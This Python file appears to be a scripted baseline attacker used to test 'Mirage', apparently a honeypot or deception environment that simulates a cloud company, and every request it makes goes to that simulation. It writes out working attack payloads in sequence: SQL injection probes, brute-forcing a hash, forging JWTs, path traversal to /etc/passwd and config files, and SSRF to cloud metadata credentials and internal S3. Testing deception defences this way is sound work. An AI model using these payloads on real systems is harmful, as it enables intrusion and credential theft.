"""Deterministic scripted baseline runner for Mirage L3/L4 end-to-end verification.

Drives an ``httpx.AsyncClient`` (either in-process ASGI or loopback HTTP) across
reconnaissance, all four simulation chains (A, B, C, D), canary credential reuse,
and the B4 <-> C4 ceiling loopback without accessing internal runtime objects.
"""

from __future__ import annotations

import base64
import hashlib
import json
import re
from dataclasses import dataclass, field

import httpx

from mirage.world.canaries import _WORDS

_HTML_PATH_RE = re.compile(r"(/internal/[a-z0-9_\-/]+)", re.IGNORECASE)
_HOST_RE = re.compile(r"\b([a-z0-9][a-z0-9\-]*\.nexacloud\.internal)\b", re.IGNORECASE)
_YAML_KID_RE = re.compile(r"^\s*jwt_kid:\s*(\S+)\s*$", re.MULTILINE)
_YAML_API_KEY_RE = re.compile(r"^\s*api_key:\s*(\S+)\s*$", re.MULTILINE)
_YAML_LOG_RE = re.compile(r"^\s*path:\s*(/var/log/\S+)\s*$", re.MULTILINE)


def _b64url_json(data: dict[str, object]) -> str:
    raw = json.dumps(data, separators=(",", ":")).encode("utf-8")
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


def build_unsigned_jwt(header: dict[str, object], payload: dict[str, object]) -> str:
    """Construct a compact JWT with a placeholder signature segment for Chain B simulation."""
    return f"{_b64url_json(header)}.{_b64url_json(payload)}.simsig"


def recover_canary_viewer_password(stored_hash: str) -> str:
    """Recover a deterministic ``viewer_password`` canary from its ``sha256$<hex>`` digest."""
    prefix = "sha256$"
    if not stored_hash.startswith(prefix):
        raise ValueError(f"expected sha256$ canary digest, got {stored_hash!r}")
    target_hex = stored_hash[len(prefix) :]
    for w1 in _WORDS:
        for w2 in _WORDS:
            for num in range(10, 100):
                candidate = f"{w1}-{w2}-{num}!"
                if hashlib.sha256(candidate.encode("utf-8")).hexdigest() == target_hex:
                    return candidate
    raise LookupError("unable to match canary viewer password digest")


@dataclass(slots=True)
class StepTrace:
    phase: str
    method: str
    url: str
    status: int
    note: str = ""


@dataclass(slots=True)
class BaselineRunSummary:
    steps: list[StepTrace] = field(default_factory=list)
    discovered_endpoints: set[str] = field(default_factory=set)
    internal_hosts: set[str] = field(default_factory=set)
    viewer_uid: int = 0
    viewer_username: str = ""
    viewer_password_hash: str = ""
    viewer_password: str = ""
    viewer_jwt: str = ""
    forged_ops_jwt: str = ""
    jwt_kid: str = ""
    api_key: str = ""
    log_path: str = "/var/log/nexacloud/app.log"
    cloud_role: str = ""
    cloud_access_key: str = ""
    s3_target_key: str = ""
    config_region: str = ""
    b4_hits: int = 0
    c4_hits: int = 0

    @property
    def total_requests(self) -> int:
        return len(self.steps)


class BaselineAgent:
    """Scripted state-machine runner walking Recon -> A -> B -> D -> B4 -> C -> D4 -> loopback."""

    def __init__(self, client: httpx.AsyncClient) -> None:
        self._client = client
        self._summary = BaselineRunSummary()

    async def _request(
        self,
        phase: str,
        method: str,
        url: str,
        *,
        note: str = "",
        headers: dict[str, str] | None = None,
        json_body: dict[str, object] | None = None,
    ) -> httpx.Response:
        resp = await self._client.request(method, url, headers=headers, json=json_body)
        self._summary.steps.append(
            StepTrace(phase=phase, method=method, url=url, status=resp.status_code, note=note)
        )
        for host in _HOST_RE.findall(resp.text):
            self._summary.internal_hosts.add(host.lower())
        return resp

    async def run(self) -> BaselineRunSummary:
        await self._run_recon()
        await self._run_chain_a()
        config_hint_path = await self._enter_chain_b()
        await self._run_chain_d_config_discovery(config_hint_path)
        await self._escalate_chain_b_to_ceiling()
        await self._run_chain_c_to_ceiling()
        await self._finish_chain_d_and_loopback_ceilings()
        return self._summary

    # ---- Phase 0: Surface reconnaissance ----------------------------------
    async def _run_recon(self) -> None:
        r_index = await self._request("recon", "GET", "/", note="landing_page")
        assert r_index.status_code == 200
        match = _HTML_PATH_RE.search(r_index.text)
        tripwire_path = match.group(1) if match else "/internal/ops-backup"

        r_robots = await self._request("recon", "GET", "/robots.txt", note="robots_txt")
        assert r_robots.status_code == 200
        for line in r_robots.text.splitlines():
            if line.lower().startswith("disallow:"):
                path = line.split(":", 1)[1].strip()
                if path:
                    self._summary.discovered_endpoints.add(path)

        r_openapi = await self._request("recon", "GET", "/api/v1/openapi.json", note="openapi")
        assert r_openapi.status_code == 200
        paths = r_openapi.json().get("paths", {})
        self._summary.discovered_endpoints.update(paths.keys())

        r_trip = await self._request("recon", "GET", tripwire_path, note="tripwire_probe")
        assert r_trip.status_code == 403

    # ---- Phase 1: Chain A (A1 -> A2 -> A3 -> A4) & viewer login -----------
    async def _run_chain_a(self) -> None:
        r_norm = await self._request(
            "chain_a", "GET", "/api/v1/reports?sort=id&limit=5", note="reports_baseline"
        )
        assert r_norm.status_code == 200

        # A1: quote syntax feedback leaks virtual relation name
        r_a1 = await self._request(
            "chain_a", "GET", "/api/v1/reports?sort=1'", note="enter_A1_syntax"
        )
        assert r_a1.status_code == 400

        # A2: column count boundary probing (min_attempts[A1]=1, min_attempts[A2]=3)
        r_a2_enter = await self._request(
            "chain_a", "GET", "/api/v1/reports?sort=1+ORDER+BY+9", note="enter_A2_order_9"
        )
        assert r_a2_enter.status_code == 400

        r_a2_try1 = await self._request(
            "chain_a", "GET", "/api/v1/reports?sort=1+ORDER+BY+6", note="A2_near_miss_order_6"
        )
        assert r_a2_try1.status_code == 400

        r_a2_try2 = await self._request(
            "chain_a", "GET", "/api/v1/reports?sort=1+ORDER+BY+5", note="A2_near_miss_order_5"
        )
        assert r_a2_try2.status_code == 200

        # A3: metadata & partial relation projection (breaks out of A2 on 3rd attempt)
        r_a3_meta = await self._request(
            "chain_a",
            "GET",
            "/api/v1/reports?q=UNION+SELECT+1,2,3,4,5+FROM+information_schema.tables",
            note="enter_A3_schema",
        )
        assert r_a3_meta.status_code == 200
        tables = {row["table_name"] for row in r_a3_meta.json()["items"]}
        assert "accounts" in tables

        # First accounts extraction at depth=3 returns partial projection (near-miss)
        r_a3_partial = await self._request(
            "chain_a",
            "GET",
            "/api/v1/reports?q=UNION+SELECT+1,2,3,4,5+FROM+accounts&offset=0",
            note="A3_partial_accounts",
        )
        assert r_a3_partial.status_code == 200
        assert "pwd_hash" not in r_a3_partial.json()["columns"]

        # Paginate accounts in A4 until the canary viewer account (sha256$ digest) is found
        offset = 0
        for _ in range(25):
            r_a4 = await self._request(
                "chain_a",
                "GET",
                f"/api/v1/reports?q=UNION+SELECT+1,2,3,4,5+FROM+accounts&offset={offset}",
                note=f"A4_accounts_offset_{offset}",
            )
            assert r_a4.status_code == 200
            body = r_a4.json()
            rows = body["items"]
            assert rows, "exhausted virtual accounts without finding canary viewer digest"
            for row in rows:
                pwd_hash = str(row.get("pwd_hash", ""))
                if pwd_hash.startswith("sha256$"):
                    self._summary.viewer_uid = int(row["id"])
                    self._summary.viewer_username = str(row["username"])
                    self._summary.viewer_password_hash = pwd_hash
                    break
            if self._summary.viewer_password_hash:
                break
            offset += len(rows)

        assert self._summary.viewer_username and self._summary.viewer_password_hash
        self._summary.viewer_password = recover_canary_viewer_password(
            self._summary.viewer_password_hash
        )

        # Authenticate with recovered canary viewer password (triggers canary replay detection)
        r_login = await self._request(
            "chain_a",
            "POST",
            "/api/v1/auth/login",
            json_body={
                "username": self._summary.viewer_username,
                "password": self._summary.viewer_password,
            },
            note="login_canary_viewer",
        )
        assert r_login.status_code == 200
        self._summary.viewer_jwt = str(r_login.json()["access_token"])

        r_me = await self._request(
            "chain_a",
            "GET",
            "/api/v1/me",
            headers={"Authorization": f"Bearer {self._summary.viewer_jwt}"},
            note="verify_viewer_profile",
        )
        assert r_me.status_code == 200

    # ---- Phase 2: Enter Chain B (B1) & observe config hint ----------------
    async def _enter_chain_b(self) -> str:
        r_b1 = await self._request(
            "chain_b",
            "GET",
            "/api/v1/tickets",
            headers={"Authorization": f"Bearer {self._summary.viewer_jwt}"},
            note="enter_B1_viewer_forbidden",
        )
        assert r_b1.status_code == 403

        # Probe modified role claims before knowing jwt_kid -> progressive hint reveals app.yaml
        probe_payload = {
            "sub": self._summary.viewer_username,
            "uid": self._summary.viewer_uid,
            "role": "ops_readonly",
        }
        r_tamper1 = await self._request(
            "chain_b",
            "GET",
            "/api/v1/tickets",
            headers={
                "Authorization": (
                    f"Bearer {build_unsigned_jwt({'alg': 'HS256', 'kid': 'default'}, probe_payload)}"
                )
            },
            note="B1_jwt_near_miss_1",
        )
        assert r_tamper1.status_code == 401

        r_tamper2 = await self._request(
            "chain_b",
            "GET",
            "/api/v1/tickets",
            headers={
                "Authorization": (
                    f"Bearer {build_unsigned_jwt({'alg': 'HS256', 'kid': 'nx-legacy'}, probe_payload)}"
                )
            },
            note="B1_jwt_near_miss_2",
        )
        assert r_tamper2.status_code == 401
        msg = r_tamper2.json()["error"]["message"]
        cfg_match = re.search(r"(/srv/[a-z0-9_./\-]+\.yaml)", msg)
        return cfg_match.group(1) if cfg_match else "/srv/nexacloud/config/app.yaml"

    # ---- Phase 3: Chain D (D1 -> D2 -> D3) to obtain jwt_kid --------------
    async def _run_chain_d_config_discovery(self, config_path: str) -> None:
        r_benign = await self._request(
            "chain_d",
            "GET",
            "/api/v1/reports/1/preview?file=report-1.txt",
            note="preview_baseline",
        )
        assert r_benign.status_code == 200

        # D1: abnormal traversal reveals virtual application root
        r_d1 = await self._request(
            "chain_d",
            "GET",
            "/api/v1/reports/1/preview?file=../README.txt",
            note="enter_D1_app_root",
        )
        assert r_d1.status_code == 400

        # D2: virtual /etc/passwd enumerates system ops accounts
        r_d2 = await self._request(
            "chain_d",
            "GET",
            "/api/v1/download?path=/etc/passwd",
            note="enter_D2_etc_passwd",
        )
        assert r_d2.status_code == 200
        assert "root:x:0:0:" in r_d2.text

        # D3: virtual app.yaml issues db_password, jwt_kid, and api_key canaries
        r_d3 = await self._request(
            "chain_d",
            "GET",
            f"/api/v1/download?path={config_path}",
            note="enter_D3_app_yaml",
        )
        assert r_d3.status_code == 200
        kid_match = _YAML_KID_RE.search(r_d3.text)
        key_match = _YAML_API_KEY_RE.search(r_d3.text)
        log_match = _YAML_LOG_RE.search(r_d3.text)
        assert kid_match is not None and key_match is not None
        self._summary.jwt_kid = kid_match.group(1)
        self._summary.api_key = key_match.group(1)
        if log_match is not None:
            self._summary.log_path = log_match.group(1)

    # ---- Phase 4: Chain B (B2 -> B3 -> B4 ceiling) ------------------------
    async def _escalate_chain_b_to_ceiling(self) -> None:
        self._summary.forged_ops_jwt = build_unsigned_jwt(
            {"alg": "HS256", "kid": self._summary.jwt_kid},
            {
                "sub": self._summary.viewer_username,
                "uid": self._summary.viewer_uid,
                "role": "ops_readonly",
            },
        )
        ops_headers = {"Authorization": f"Bearer {self._summary.forged_ops_jwt}"}

        # B2: semi-accepted ops_readonly token lists tickets
        r_b2 = await self._request(
            "chain_b", "GET", "/api/v1/tickets?limit=5", headers=ops_headers, note="enter_B2"
        )
        assert r_b2.status_code == 200
        assert r_b2.json()["effective_role"] == "ops_readonly"

        # min_attempts[B2]=2 -> inspect ticket #2 (near-miss), then ticket #1 (enters B3)
        r_b2_t2 = await self._request(
            "chain_b", "GET", "/api/v1/tickets/2", headers=ops_headers, note="B2_ticket_2"
        )
        assert r_b2_t2.status_code == 200

        r_b3 = await self._request(
            "chain_b", "GET", "/api/v1/tickets/1", headers=ops_headers, note="enter_B3_ticket_1"
        )
        assert r_b3.status_code == 200
        comments_blob = json.dumps(r_b3.json()["comments"])
        assert "/api/v1/integrations/webhooks/test" in comments_blob

        # B4 ceiling: admin surface demands offline X-Approval-Token archived in internal S3
        r_b4 = await self._request(
            "chain_b",
            "GET",
            "/api/v1/admin/approvals",
            headers=ops_headers,
            note="enter_B4_ceiling",
        )
        assert r_b4.status_code == 403
        assert r_b4.json()["error"]["code"] == "offline_approval_required"
        self._summary.b4_hits += 1

    # ---- Phase 5: Chain C (C1 -> C2 -> C3 -> C4 ceiling) ------------------
    async def _run_chain_c_to_ceiling(self) -> None:
        webhook_ep = "/api/v1/integrations/webhooks/test"

        # C1: external URL times out deterministically
        r_c1 = await self._request(
            "chain_c",
            "POST",
            webhook_ep,
            json_body={"url": "https://example.org/finops-hook"},
            note="enter_C1_external_timeout",
        )
        assert r_c1.status_code == 504

        # C2: internal enumeration (min_attempts[C1]=1 -> enter C2; min_attempts[C2]=2)
        r_c2_enter = await self._request(
            "chain_c",
            "POST",
            webhook_ep,
            json_body={"url": "http://169.254.169.254/latest/meta-data/"},
            note="enter_C2_metadata_root",
        )
        assert r_c2_enter.status_code == 200

        r_c2_miss = await self._request(
            "chain_c",
            "POST",
            webhook_ep,
            json_body={"url": "http://10.240.0.15:8080/healthz"},
            note="C2_internal_unregistered",
        )
        assert r_c2_miss.status_code in {502, 504}

        r_c2_roles = await self._request(
            "chain_c",
            "POST",
            webhook_ep,
            json_body={"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials"},
            note="C2_metadata_role_list",
        )
        assert r_c2_roles.status_code == 200
        role_name = r_c2_roles.json()["body_preview"].strip().splitlines()[0]
        assert role_name
        self._summary.cloud_role = role_name

        # C3: temporary cloud credentials canary issuance
        r_c3 = await self._request(
            "chain_c",
            "POST",
            webhook_ep,
            json_body={
                "url": (
                    f"http://169.254.169.254/latest/meta-data/iam/security-credentials/{role_name}"
                )
            },
            note="enter_C3_metadata_creds",
        )
        assert r_c3.status_code == 200
        creds = json.loads(r_c3.json()["body_preview"])
        self._summary.cloud_access_key = str(creds["AccessKeyId"])
        assert self._summary.cloud_access_key.startswith("NXAK")

        # Follow B4 clue to internal S3 approval archive: list succeeds, GetObject hits C4 ceiling
        r_s3_list = await self._request(
            "chain_c",
            "POST",
            webhook_ep,
            json_body={"url": "http://s3.nexacloud.internal:9000/finops-approvals/tokens"},
            note="C3_s3_list_tokens",
        )
        assert r_s3_list.status_code == 200
        objects = json.loads(r_s3_list.json()["body_preview"])["objects"]
        self._summary.s3_target_key = str(objects[0]["key"])

        r_c4 = await self._request(
            "chain_c",
            "POST",
            webhook_ep,
            json_body={
                "url": (
                    f"http://s3.nexacloud.internal:9000/finops-approvals/"
                    f"{self._summary.s3_target_key}"
                )
            },
            note="enter_C4_s3_policy_ceiling",
        )
        assert r_c4.status_code == 403
        self._summary.c4_hits += 1

    # ---- Phase 6: Chain D4 completion + B4 / C4 ceiling loopback ----------
    async def _finish_chain_d_and_loopback_ceilings(self) -> None:
        # Advance Chain D from D3 -> D4 via paginated application log stream
        r_d3_log_preview = await self._request(
            "chain_d",
            "GET",
            f"/api/v1/reports/1/preview?file=../../..{self._summary.log_path}",
            note="D3_log_truncated_near_miss",
        )
        assert r_d3_log_preview.status_code == 200
        assert r_d3_log_preview.json().get("truncated") is True

        r_d4 = await self._request(
            "chain_d",
            "GET",
            f"/api/v1/download?path={self._summary.log_path}&page=0",
            note="enter_D4_full_app_log",
        )
        assert r_d4.status_code == 200
        assert "peer=" in r_d4.text

        # C4 ceiling points to config center region policy & app.yaml -> follow loopback
        r_cfg_kv = await self._request(
            "ceiling_loopback",
            "GET",
            (
                "/api/v1/reports/export"
                "?template_url=http://config.nexacloud.internal:8500/v1/kv/finops/region"
            ),
            note="loopback_config_center_region",
        )
        assert r_cfg_kv.status_code == 200
        kv = json.loads(r_cfg_kv.json()["body_preview"])["kv"]
        self._summary.config_region = str(kv["finops/region"])

        r_recheck_yaml = await self._request(
            "ceiling_loopback",
            "GET",
            "/api/v1/reports/1/preview?file=../../../srv/nexacloud/config/app.yaml",
            note="loopback_recheck_D3_yaml",
        )
        assert r_recheck_yaml.status_code == 200

        # Retry C4 ceiling carrying cloud canary credentials & region header -> still 403 ceiling
        r_c4_retry = await self._request(
            "ceiling_loopback",
            "POST",
            "/api/v1/integrations/webhooks/test",
            headers={
                "X-Cloud-Access-Key": self._summary.cloud_access_key,
                "X-Finops-Region": self._summary.config_region,
            },
            json_body={
                "url": (
                    f"http://s3.nexacloud.internal:9000/finops-approvals/"
                    f"{self._summary.s3_target_key}"
                )
            },
            note="loopback_retry_C4_ceiling",
        )
        assert r_c4_retry.status_code == 403
        self._summary.c4_hits += 1

        # Retry B4 ceiling carrying extracted api_key as candidate approval token -> still 403
        r_b4_retry = await self._request(
            "ceiling_loopback",
            "POST",
            "/api/v1/admin/approvals",
            headers={
                "Authorization": f"Bearer {self._summary.forged_ops_jwt}",
                "X-Approval-Token": self._summary.api_key,
            },
            json_body={"action": "approve_export", "region": self._summary.config_region},
            note="loopback_retry_B4_ceiling",
        )
        assert r_b4_retry.status_code == 403
        assert r_b4_retry.json()["error"]["code"] == "invalid_approval_token"
        self._summary.b4_hits += 1

        # Long-tail unmapped route probe (validates non-LLM uniform 404 or Tier-3 fallback)
        r_unmapped = await self._request(
            "ceiling_loopback",
            "GET",
            "/api/v1/legacy/approvals-sync",
            headers={"Authorization": f"Bearer {self._summary.forged_ops_jwt}"},
            note="long_tail_unmapped_probe",
        )
        assert r_unmapped.status_code in {200, 404}
